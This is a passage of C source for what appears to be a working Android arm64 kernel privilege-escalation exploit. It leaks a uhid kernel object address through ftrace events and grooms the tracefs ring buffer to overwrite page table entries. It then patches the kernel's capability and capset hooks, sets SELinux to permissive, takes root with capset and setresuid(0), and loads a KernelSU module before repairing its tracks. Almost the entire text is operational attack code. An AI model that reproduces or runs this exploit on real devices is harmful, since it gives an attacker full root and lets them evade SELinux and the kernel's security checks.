    umh_put64(pg1, 0x2c0, base_va + 0x18);
    pg1[UMH_P1_REPORT_RUN] = 1;
    umh_put32(pg1, UMH_P1_REPORT_ID, 1);
    umh_put32(pg1, UMH_P1_REPORT_TYPE, UMH_EV_GET_REPORT_REPLY);
    pg0[UMH_OFF_RUNNING] = 1;
    umh_dsb(); umh_isb();
    (void)unlink(marker_path);
    uint32_t ev8[2] = { UMH_EV_GET_REPORT_REPLY, 1U };
    errno = 0;
    ssize_t wn = write(g_uhid_fd, ev8, sizeof(ev8));
    int we = errno;
    logmsg("UMH trigger write rc=%zd errno=%d", wn, we);
    /* restore uhid fields */
    umh_put64(pg1, 0x2b8, head_va);
    umh_put64(pg1, 0x2c0, head_va);
    pg1[UMH_P1_REPORT_RUN] = 0;
    umh_put32(pg1, UMH_P1_REPORT_ID, 0);
    umh_put32(pg1, UMH_P1_REPORT_TYPE, 0);
    pg0[UMH_OFF_RUNNING] = 0;
    umh_dsb(); umh_isb();
    return wn == (ssize_t)sizeof(ev8) ? 0 : -1;
}
static int marker_contains(const char *path, const char *needle, char *out, size_t outsz) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) return 0;
    static char tb[2048];
    ssize_t n = read(fd, tb, sizeof(tb) - 1);
    close(fd);
    if (n <= 0) return 0;
    tb[n] = 0;
    if (out && outsz) snprintf(out, outsz, "%s", tb);
    return strstr(tb, needle) != NULL;
}

static int abort_cleanup(const char *why, int code) {
    logmsg("ABORT %s", why);
    cleanup_tracefs(g_orig_buf_kb);
    keeper_release();
    return code;
}

/* ---------------- main ---------------- */
int main(int argc, char **argv) {
    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc > 4 && strcmp(argv[1], "--patchtest") == 0) {
        int fd = open(argv[2], O_RDONLY);
        if (fd < 0) return 2;
        struct stat st; fstat(fd, &st);
        uint8_t *buf = malloc((size_t)st.st_size);
        size_t n = (size_t)st.st_size;
        ssize_t rn = read(fd, buf, n); close(fd);
        if (rn != st.st_size) return 3;
        uint64_t sl = strtoull(argv[3], NULL, 0);
        int patched = 0;
        int r = patch_module_syms(buf, (size_t)n, sl, &patched);
        if (argc > 5 && r == 0) {
            char magic[256];
            snprintf(magic, sizeof(magic), "%s SMP preempt mod_unload modversions aarch64", argv[5]);
            r = patch_vermagic(&buf, &n, magic);
        }
        printf("patchtest rc=%d patched=%d len=%zd\n", r, patched, n);
        int ofd = open(argv[4], O_WRONLY | O_CREAT | O_TRUNC, 0644);
        if (ofd >= 0) { write(ofd, buf, n); close(ofd); }
        free(buf);
        return r == 0 && patched == KG_SYMS_LINK_N ? 0 : 1;
    }
    g_t0 = now_us();
    g_pid = (int)syscall(SYS_gettid);
    prctl(PR_SET_NAME, "bpfprobe", 0, 0, 0);
    logmsg("fast769c start tid=%d uid=%d", g_pid, (int)getuid());

    /* precheck */
    {
        char b[4096];
        int ok = 1;
        if (read_file(TRACING_ON, b, sizeof(b)) < 0 || atoi(b) != 0) { logmsg("PRECHECK tracing_on != 0"); ok = 0; }
        if (read_file(SYNTH, b, sizeof(b)) < 0 || strstr(b, "\nev\t") || strncmp(b, "ev\t", 3) == 0) { logmsg("PRECHECK synth present: [%s]", b); ok = 0; }
        if (read_file(TRIG, b, sizeof(b)) < 0 || strstr(b, "hist:") || strstr(b, "enable_event:") || strstr(b, "disable_event:")) { logmsg("PRECHECK trigger active"); ok = 0; }
        if (read_file(TR "/events/kmem/rss_stat/enable", b, sizeof(b)) < 0 || atoi(b) != 0) { logmsg("PRECHECK rss_stat enable != 0"); ok = 0; }
        if (read_file(TR "/options/overwrite", b, sizeof(b)) < 0 || atoi(b) != 1) { logmsg("PRECHECK overwrite != 1"); ok = 0; }
        if (read_file(TR "/buffer_size_kb", b, sizeof(b)) < 0) { logmsg("PRECHECK no buffer_size_kb"); ok = 0; }
        else g_orig_buf_kb = atoi(b);
        if (g_orig_buf_kb <= 0) { logmsg("PRECHECK bad buffer_size_kb=%d", g_orig_buf_kb); ok = 0; }
        if (!ok) { logmsg("ABORT precheck"); return 2; }
        if (read_file(TR "/events/kmem/kmalloc/enable", b, sizeof(b)) > 0) g_kmalloc_was = atoi(b) != 0;
        logmsg("PRECHECK ok buffer=%d kmalloc_was=%d", g_orig_buf_kb, g_kmalloc_was);
    }
    if (pin_cpu(TCPU) != 0) { logmsg("ABORT pin"); return 2; }
    snprintf(g_cpu_trace, sizeof(g_cpu_trace), TR "/per_cpu/cpu%d/trace", TCPU);
    snprintf(g_stats_path, sizeof(g_stats_path), TR "/per_cpu/cpu%d/stats", TCPU);
    g_pool_sz = 16 << 20;
    g_pool = mmap(NULL, g_pool_sz, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (g_pool == MAP_FAILED) { logmsg("ABORT pool"); return 2; }
    for (int i = 0; i < 64; i++) g_pool[i * 4096] = 0;
    g_pool_off = 64 * 4096;
    memset(g_mbuf, 'A', sizeof(g_mbuf));
    touch_stack(16);
    g_marker_fd = open(TR "/trace_marker", O_WRONLY);
    g_on_fd = open(TRACING_ON, O_WRONLY);
    g_stats_fd = open(g_stats_path, O_RDONLY);
    if (g_marker_fd < 0 || g_on_fd < 0 || g_stats_fd < 0) { logmsg("ABORT fds"); return 2; }
    keeper_start();

    /* synth event + triggers */
    if (write_append(SYNTH, "ev long[] st; char[] s") != 0) return abort_cleanup("synth", 3);
    if (write_append(TRIG, "enable_event:synthetic:ev") != 0) return abort_cleanup("enable ev", 3);
    fault_page(); /* warm: clear SOFT_DISABLED */
    if (write_append(TRIG, "enable_event:kmem:kmalloc") != 0) return abort_cleanup("enable km", 3);
    fault_page();
    tmark("triggers_ready");

    /* uhid leak */
    reset_cpu7(); ts(1);
    g_uhid_fd = open(UHID, O_RDWR);
    ts(0);
    if (g_uhid_fd < 0) return abort_cleanup("open uhid", 3);
    {
        char p[128]; snprintf(p, sizeof(p), TR "/per_cpu/cpu%d/trace_pipe_raw", TCPU);
        int rfd = open(p, O_RDONLY | O_NONBLOCK);
        uint8_t rb[8192];
        ssize_t n = rfd >= 0 ? read(rfd, rb, sizeof(rb)) : -1;
        if (rfd >= 0) close(rfd);
        g_obj = n > 0 ? parse_kmalloc(rb, (size_t)n) : 0;
    }
    if (!g_obj) return abort_cleanup("leak", 3);
    g_input_buf = g_obj + 0x48;
    logmsg("leak obj=0x%llx input_buf=0x%llx", (unsigned long long)g_obj, (unsigned long long)g_input_buf);
    keeper_hold_fd(g_uhid_fd);
    tmark("leak_done");

    /* hist (size=128 map, constant-typed vars) */
    {
        char hist[512];
        snprintf(hist, sizeof(hist),
                 "hist:size=128:keys=common_pid:v0=size*0+0x%llx:v1=size*0+0x1000:"
                 "onmatch(kmem.rss_stat).ev($v0,$v1) if common_pid == %d && member == 1",
                 (unsigned long long)g_input_buf, g_pid);
        if (write_append(TRIG, hist) != 0) return abort_cleanup("hist", 3);
    }
    tmark("hist_added");

    /* signature low32 of PTE_zero = (PA_BASE+OFF_PA_Z)|0xfc3 */
    {
        uint64_t pz = (PA_BASE + OFF_PA_Z) | PTE_ZERO_FLAGS;
        g_sig = (uint32_t)(pz & 0xffffffffULL);
        logmsg("PTE_zero=0x%llx sig=0x%x", (unsigned long long)pz, g_sig);
    }

    /* grooming: shrink 1410->7, parallel spray 2048 x 8, grow 7->11, spray_b 64 */
    if (write_plain(TR "/buffer_size_kb", "7") != 0) return abort_cleanup("shrink", 4);
    tmark("shrink");
    if (spray_all_parallel(SPRAY_N, 0xff) != 0) return abort_cleanup("spray", 4);
    tmark("spray_parallel");
    pin_cpu(TCPU);
    if (write_plain(TR "/buffer_size_kb", "11") != 0) return abort_cleanup("grow", 4);
    if (spray_one_cpu(TCPU, SPRAY_B) != 0) return abort_cleanup("spray_b", 4);
    tmark("grow_sprayb");

    /* oracle: probe until HIT (cycle 4), retry shrink+grow+spray_b up to 6 */
    int hit = 0;
    for (int att = 0; att < 6 && !hit; att++) {
        if (att > 0) {
            pin_cpu(TCPU);
            write_plain(TR "/buffer_size_kb", "7");
            write_plain(TR "/buffer_size_kb", "11");
            spray_one_cpu(TCPU, SPRAY_B);
            logmsg("oracle retry attempt=%d", att);
        }
        for (int probe = 0; probe < 4; probe++) {
            int is_sig = 0;
            int r = do_oracle_completed(0, &is_sig, 8);
            if (r <= 0) { logmsg("oracle probe error rc=%d", r); break; }
            if (is_sig) { hit = 1; logmsg("oracle HIT probe=%d attempt=%d", probe, att); break; }
        }
    }
    check(hit, "oracle_hit");
    if (!hit) return abort_cleanup("no oracle hit", 5);
    tmark("oracle_hit");

    /* rotation: one extra completed probe -> validated page at ring index 1 */
    {
        int is_sig = 0;
        int r = do_oracle_completed(0, &is_sig, 8);
        if (r != 1) return abort_cleanup("rotate probe", 5);
    }
    tmark("rotate");

    /* write round: PTE[0]=PA_S (signal), PTE[1]=PA_K (keys), PTE[2]=PA_S */
    uint64_t V[16], q[16];
    for (int k = 0; k < 16; k++) V[k] = 0;
    for (int k = 0; k <= 14; k++) V[k] = (PA_BASE + OFF_PA_Z) | PTE_ZERO_FLAGS;
    V[0] = (PA_BASE + OFF_PA_S) | PTE_FLAGS_N;
    V[1] = (PA_BASE + OFF_PA_K) | PTE_FLAGS_N;
    V[2] = (PA_BASE + OFF_PA_S) | PTE_FLAGS_N;
    {
        uint64_t pa_uhid = (g_obj & ~0xfffULL) - 0xffffff8000000000ULL;
        V[3] = (pa_uhid + 0x0000ULL) | PTE_FLAGS_N;
        V[4] = (pa_uhid + 0x1000ULL) | PTE_FLAGS_N;
        V[5] = (pa_uhid + 0x2000ULL) | PTE_FLAGS_N;
    }
    V[15] = 0;
    pack_ptes(V, q);
    int wr = -1, oob_possible = 0;
    for (int i = 0; i < 8; i++) {
        int r = do_round(1, q);
        if (r == 0) { wr = 0; oob_possible = 1; break; }
        if (r == 2) oob_possible = 1; /* ambiguous: OOB may have happened */
        logmsg("write round attempt=%d rc=%d", i, r);
    }
    check(wr == 0, "write_round_exact");
    tmark("write_round");

    /* find hit region: scan page 0 offset 0x630 from a CPU that never
     * touched that range (spray thread on CPU c touched mapping c). */
    uint8_t *region = NULL;
    {
        for (int m = 0; m < g_sn && !region; m++) {
            pin_cpu((g_scpu[m] + 1) % 8);
            uint8_t *base = g_sbase[m];
            for (int i = 0; i < g_scnt[m]; i++) {
                uint8_t *r = base + (size_t)i * (2u << 20);
                uint32_t w = *(volatile uint32_t *)(r + 0x630);
                if ((w & 0xffu) == 1u && ((w >> 8) & 0xffu) == 1u) {
                    region = r;
                    logmsg("scan HIT map=%d idx=%d base=%p w=0x%x", m, i, (void *)r, w);
                    break;
                }
            }
        }
    }
    check(region != NULL, "region_found");
    if (!region) {
        if (!oob_possible) {
            check(0, "write_round_no_oob");
            return abort_cleanup("scan failed without OOB", 7);
        }
        logmsg("scan failed after OOB -> parking (uncertain PTE state)");
        check(0, "region_found_abort");
        pause_retain("scan_failed_after_oob");
    }
    tmark("scan");

    /* validate keys page via PTE[1] (page 1 never touched before: no stale TLB) */
    uint64_t slide = 0, c0=0,c1=0,c2=0,c3=0,s0=0,s1=0,s2=0;
    int slots_ok = 0;
    {
        volatile uint8_t *k = region + 0x1000;
        c0 = *(volatile uint64_t *)(k + 0x900); c1 = *(volatile uint64_t *)(k + 0x918);
        c2 = *(volatile uint64_t *)(k + 0x930); c3 = *(volatile uint64_t *)(k + 0x948);
        s0 = *(volatile uint64_t *)(k + 0x888); s1 = *(volatile uint64_t *)(k + 0x8a0);
        s2 = *(volatile uint64_t *)(k + 0x8b8);
        uint32_t a0 = *(volatile uint32_t *)(k + 0x908), a1 = *(volatile uint32_t *)(k + 0x920);
        uint32_t a2 = *(volatile uint32_t *)(k + 0x938), a3 = *(volatile uint32_t *)(k + 0x950);
        uint32_t as0 = *(volatile uint32_t *)(k + 0x890), as1 = *(volatile uint32_t *)(k + 0x8a8);
        uint32_t as2 = *(volatile uint32_t *)(k + 0x8c0);
        uint32_t ew = *(volatile uint32_t *)(region + 0x630);
        slide = c0 - LK_CAP_CAPABLE;
        logmsg("keys c0=0x%llx c1=0x%llx c2=0x%llx c3=0x%llx s0=0x%llx s1=0x%llx s2=0x%llx slide=0x%llx ew=0x%x",
               (unsigned long long)c0,(unsigned long long)c1,(unsigned long long)c2,(unsigned long long)c3,
               (unsigned long long)s0,(unsigned long long)s1,(unsigned long long)s2,(unsigned long long)slide, ew);
        int sb = (slide >= SLIDE_MIN && slide < SLIDE_MAX && (slide & (SLIDE_ALIGN - 1)) == 0);
        slots_ok = (c1 == LK_SAFESETID_CAPABLE + slide && c2 == LK_SELINUX_CAPABLE + slide &&
                    c3 == LK_BPF_LSM_CAPABLE + slide && s0 == LK_CAP_CAPSET + slide &&
                    s1 == LK_SELINUX_CAPSET + slide && s2 == LK_BPF_LSM_CAPSET + slide &&
                    a0 == 1 && a1 == 1 && a2 == 1 && a3 == 1 && as0 == 1 && as1 == 1 && as2 == 1 &&
                    s2 != 0 && sb && (ew & 0xffu) == 1u);
    }
    check(slots_ok, "slots_valid");
    if (!slots_ok) {
        logmsg("slots invalid -> repair and abort");
        uint64_t Vr[16], qr[16];
        for (int k = 0; k < 16; k++) Vr[k] = 0;
        for (int k = 0; k <= 14; k++) Vr[k] = (PA_BASE + OFF_PA_Z) | PTE_ZERO_FLAGS;
        pack_ptes(Vr, qr);
        int rok = 0;
        for (int i = 0; i < 12 && !rok; i++) { if (do_round(1, qr) == 0) rok = 1; }
        if (!rok) { logmsg("slots-invalid repair failed -> parking"); pause_retain("slots_invalid_repair_failed"); }
        {
            int mp1 = mprotect(region, 2u << 20, PROT_NONE);
            int mp2 = mprotect(region, 2u << 20, PROT_READ);
            uint64_t v0 = *(volatile uint64_t *)(region + 0x1000 + 0x900);
            logmsg("slots-invalid repair mprotect=%d/%d read=0x%llx", mp1, mp2, (unsigned long long)v0);
            if (mp1 || mp2 || v0) pause_retain("slots_invalid_repair_verify_failed");
        }
        return abort_cleanup("slots invalid", 6);
    }
    tmark("validate");

    /* escalate: keys bypass + enforcing=0 + capset(full) + setresuid(0).
     * NOTE: the capset LSM hook is replaced by bpf_lsm_capset (returns 0
     * without setting cred caps), so CapEff stays 0 after setresuid(0);
     * the static_call capable bypass MUST stay active through init_module. */
    {
        volatile uint8_t *k = region + 0x1000;
        *(volatile uint64_t *)(k + 0x900) = c3; *(volatile uint64_t *)(k + 0x918) = c3; *(volatile uint64_t *)(k + 0x930) = c3;
        *(volatile uint64_t *)(k + 0x888) = s2; *(volatile uint64_t *)(k + 0x8a0) = s2; *(volatile uint64_t *)(k + 0x8b8) = s2;
        __asm__ __volatile__("dsb ish" ::: "memory");
        *(volatile uint8_t *)(region + 0x630) = 0;
        __asm__ __volatile__("dsb ish" ::: "memory");
        struct { uint32_t version; int pid; } hdr = { 0x20080522, 0 };
        struct { uint32_t effective, permitted, inheritable; } data[2];
        data[0].effective = data[0].permitted = data[0].inheritable = 0xffffffffu;
        data[1].effective = data[1].permitted = data[1].inheritable = 0x1ffu;
        long cr = syscall(SYS_capset, &hdr, data);
        int sr = setresuid(0, 0, 0);
        logmsg("escalate capset rc=%ld setresuid rc=%d uid=%d euid=%d", cr, sr, (int)getuid(), (int)geteuid());
        if (getuid() != 0 || geteuid() != 0) {
            /* restore keys + enforcing, repair, cleanup, exit (no park) */
            *(volatile uint64_t *)(k + 0x900) = c0; *(volatile uint64_t *)(k + 0x918) = c1; *(volatile uint64_t *)(k + 0x930) = c2;
            *(volatile uint64_t *)(k + 0x888) = s0; *(volatile uint64_t *)(k + 0x8a0) = s1; *(volatile uint64_t *)(k + 0x8b8) = s2;
            __asm__ __volatile__("dsb ish" ::: "memory");
            *(volatile uint8_t *)(region + 0x630) = 1;
            __asm__ __volatile__("dsb ish" ::: "memory");
            uint64_t Vr[16], qr[16];
            for (int i = 0; i < 16; i++) Vr[i] = 0;
            for (int i = 0; i <= 14; i++) Vr[i] = (PA_BASE + OFF_PA_Z) | PTE_ZERO_FLAGS;
            pack_ptes(Vr, qr);
            int rok = 0;
            for (int i = 0; i < 12 && !rok; i++) if (do_round(1, qr) == 0) rok = 1;
            if (!rok) pause_retain("escalate_failed_repair_failed");
            check(0, "uid_is_0");
            return abort_cleanup("escalate failed", 8);
        }
        check(1, "uid_is_0");
    }
    tmark("escalate");

    /* gate.  Preferred: kernel-domain UMH helper runs init_module with real
     * init_cred (no capability bypass needed), so the static_call keys can be
     * restored and the PTE repair + tracefs cleanup (71ms) overlap the module
     * init (~193ms).  Fallback: in-process init_module with keys still patched. */
    const char *umh_helper = "/data/local/tmp/fast769c_helper";
    const char *umh_marker = "/data/local/tmp/fast769c_umh_marker.txt";
    int helper_running = 0;
    int gate_rc = -1;
    int used_umh = 0;
    if (!getenv("NOLOAD") && access(umh_helper, X_OK) == 0) {
        uint8_t *pg0 = region + 3 * 0x1000, *pg1 = region + 4 * 0x1000, *pg2 = region + 5 * 0x1000;
        int tr = umh_trigger_direct(pg0, pg1, pg2, g_obj, slide, umh_helper, umh_marker);
        if (tr == 0) {
            char mb[2048];
            for (int i = 0; i < 100 && !helper_running; i++) {
                if (marker_contains(umh_marker, "KSU_HELPER_START", mb, sizeof(mb))) helper_running = 1;
                else usleep(1000);
            }
            logmsg("UMH helper start: running=%d marker=[%.120s]", helper_running, helper_running ? mb : "");
        } else {
            logmsg("UMH trigger failed rc=%d -> fallback in-process gate", tr);
        }
    }
    if (helper_running) {
        used_umh = 1;
        /* helper has real root creds: restore static_call keys now */
        {
            volatile uint8_t *k = region + 0x1000;
            *(volatile uint64_t *)(k + 0x900) = c0; *(volatile uint64_t *)(k + 0x918) = c1; *(volatile uint64_t *)(k + 0x930) = c2;
            *(volatile uint64_t *)(k + 0x888) = s0; *(volatile uint64_t *)(k + 0x8a0) = s1; *(volatile uint64_t *)(k + 0x8b8) = s2;
            __asm__ __volatile__("dsb ish" ::: "memory");
            int restored = (*(volatile uint64_t *)(k + 0x900) == c0 && *(volatile uint64_t *)(k + 0x918) == c1 &&
                            *(volatile uint64_t *)(k + 0x930) == c2 && *(volatile uint64_t *)(k + 0x888) == s0 &&
                            *(volatile uint64_t *)(k + 0x8a0) == s1 && *(volatile uint64_t *)(k + 0x8b8) == s2);
            check(restored, "static_call_keys_restored");
        }
        tmark("keys_restored");
        /* repair while the helper runs init_module */
        {
            uint64_t Vr[16], qr[16];
            for (int k = 0; k < 16; k++) Vr[k] = 0;
            for (int k = 0; k <= 14; k++) Vr[k] = (PA_BASE + OFF_PA_Z) | PTE_ZERO_FLAGS;
            pack_ptes(Vr, qr);
            int ok = 0;
            for (int i = 0; i < 12 && !ok; i++) {
                int r = do_round(1, qr);
                if (r == 0) { ok = 1; break; }
                logmsg("repair attempt=%d rc=%d", i, r);
            }
            if (!ok) { logmsg("repair failed -> parking"); pause_retain("repair_failed"); }
        }
        {
            int mp1 = mprotect(region, 2u << 20, PROT_NONE);
            int mp2 = mprotect(region, 2u << 20, PROT_READ);
            uint64_t v0 = *(volatile uint64_t *)(region + 0x0000);
            uint64_t v1 = *(volatile uint64_t *)(region + 0x630);
            uint64_t v2 = *(volatile uint64_t *)(region + 0x1000 + 0x900);
            uint64_t v3 = *(volatile uint64_t *)(region + 0x2000 + 0x630);
            logmsg("repair verify mprotect=%d/%d reads=0x%llx/0x%llx/0x%llx/0x%llx",
                   mp1, mp2, (unsigned long long)v0, (unsigned long long)v1,
                   (unsigned long long)v2, (unsigned long long)v3);
            check(mp1 == 0 && mp2 == 0 && v0 == 0 && v1 == 0 && v2 == 0 && v3 == 0, "repair_verified");
            if (v0 || v1 || v2 || v3) pause_retain("repair_verify_failed");
        }
        tmark("repair");
        cleanup_tracefs(g_orig_buf_kb);
        tmark("cleanup_done");
        /* wait for helper's init_module to finish */
        {
            char mb[2048] = {0};
            int done = 0;
            for (int i = 0; i < 600 && !done; i++) {
                if (marker_contains(umh_marker, "KSU_HELPER_DONE", mb, sizeof(mb))) done = 1;
                else usleep(1000);
            }
            if (!done && module_live()) { done = 1; snprintf(mb, sizeof(mb), "live(no marker)"); }
            logmsg("UMH helper done=%d marker=[%.200s]", done, mb);
            gate_rc = (done && (strstr(mb, "ok=1") || module_live())) ? 0 : -1;
            check(gate_rc == 0, "gate_kernelsu_loaded");
        }
        tmark("gate_done");
    } else {
        if (getenv("NOLOAD")) {
            gate_rc = 0;
            logmsg("NOLOAD: skip gate (validation run, kernelsu not loaded)");
        } else {
            gate_rc = gate_load_kernelsu(slide);
            check(gate_rc == 0, "gate_kernelsu_loaded");
        }
        tmark("gate_done");
        {
            volatile uint8_t *k = region + 0x1000;
            *(volatile uint64_t *)(k + 0x900) = c0; *(volatile uint64_t *)(k + 0x918) = c1; *(volatile uint64_t *)(k + 0x930) = c2;
            *(volatile uint64_t *)(k + 0x888) = s0; *(volatile uint64_t *)(k + 0x8a0) = s1; *(volatile uint64_t *)(k + 0x8b8) = s2;
            __asm__ __volatile__("dsb ish" ::: "memory");
            int restored = (*(volatile uint64_t *)(k + 0x900) == c0 && *(volatile uint64_t *)(k + 0x918) == c1 &&
                            *(volatile uint64_t *)(k + 0x930) == c2 && *(volatile uint64_t *)(k + 0x888) == s0 &&
                            *(volatile uint64_t *)(k + 0x8a0) == s1 && *(volatile uint64_t *)(k + 0x8b8) == s2);
            check(restored, "static_call_keys_restored");
        }
        tmark("keys_restored");
        {
            uint64_t Vr[16], qr[16];
            for (int k = 0; k < 16; k++) Vr[k] = 0;
            for (int k = 0; k <= 14; k++) Vr[k] = (PA_BASE + OFF_PA_Z) | PTE_ZERO_FLAGS;
            pack_ptes(Vr, qr);
            int ok = 0;
            for (int i = 0; i < 12 && !ok; i++) {
                int r = do_round(1, qr);
                if (r == 0) { ok = 1; break; }
                logmsg("repair attempt=%d rc=%d", i, r);
            }
            if (!ok) { logmsg("repair failed -> parking"); pause_retain("repair_failed"); }
        }
        {
            int mp1 = mprotect(region, 2u << 20, PROT_NONE);
            int mp2 = mprotect(region, 2u << 20, PROT_READ);
            uint64_t v0 = *(volatile uint64_t *)(region + 0x0000);
            uint64_t v1 = *(volatile uint64_t *)(region + 0x630);
            uint64_t v2 = *(volatile uint64_t *)(region + 0x1000 + 0x900);
            uint64_t v3 = *(volatile uint64_t *)(region + 0x2000 + 0x630);
            logmsg("repair verify mprotect=%d/%d reads=0x%llx/0x%llx/0x%llx/0x%llx",
                   mp1, mp2, (unsigned long long)v0, (unsigned long long)v1,
                   (unsigned long long)v2, (unsigned long long)v3);
            check(mp1 == 0 && mp2 == 0 && v0 == 0 && v1 == 0 && v2 == 0 && v3 == 0, "repair_verified");
            if (v0 || v1 || v2 || v3) pause_retain("repair_verify_failed");
        }
        tmark("repair");
        cleanup_tracefs(g_orig_buf_kb);
        tmark("cleanup_done");
    }
    logmsg("gate path: %s", used_umh ? "umh-parallel" : "in-process");

    /* restore enforcing=1 via sysfs (permissive window) */
    {
        int fd = open("/sys/fs/selinux/enforce", O_WRONLY);
        ssize_t n = fd >= 0 ? write(fd, "1", 1) : -1;
        if (fd >= 0) close(fd);
        char b[32] = {0};
        int n2 = read_file("/sys/fs/selinux/enforce", b, sizeof(b));
        logmsg("enforce restore write=%zd readback=[%s] rc=%d", n, b, n2);
        check(atoi(b) == 1, "enforcing_restored_1");
    }
    /* final state checks */
    {
        char b[4096];
        read_file(TR "/buffer_size_kb", b, sizeof(b));
        logmsg("final buffer_size_kb=%s (orig %d)", b, g_orig_buf_kb);
        read_file(TRIG, b, sizeof(b));
        logmsg("final trigger=[%.120s]", b);
        read_file(SYNTH, b, sizeof(b));
        logmsg("final synthetic_events=[%.160s]", b);
    }
    keeper_release();
    logmsg("RESULT fail_count=%d", g_fail);
    tmark("end");
    return g_fail ? 1 : 0;
}
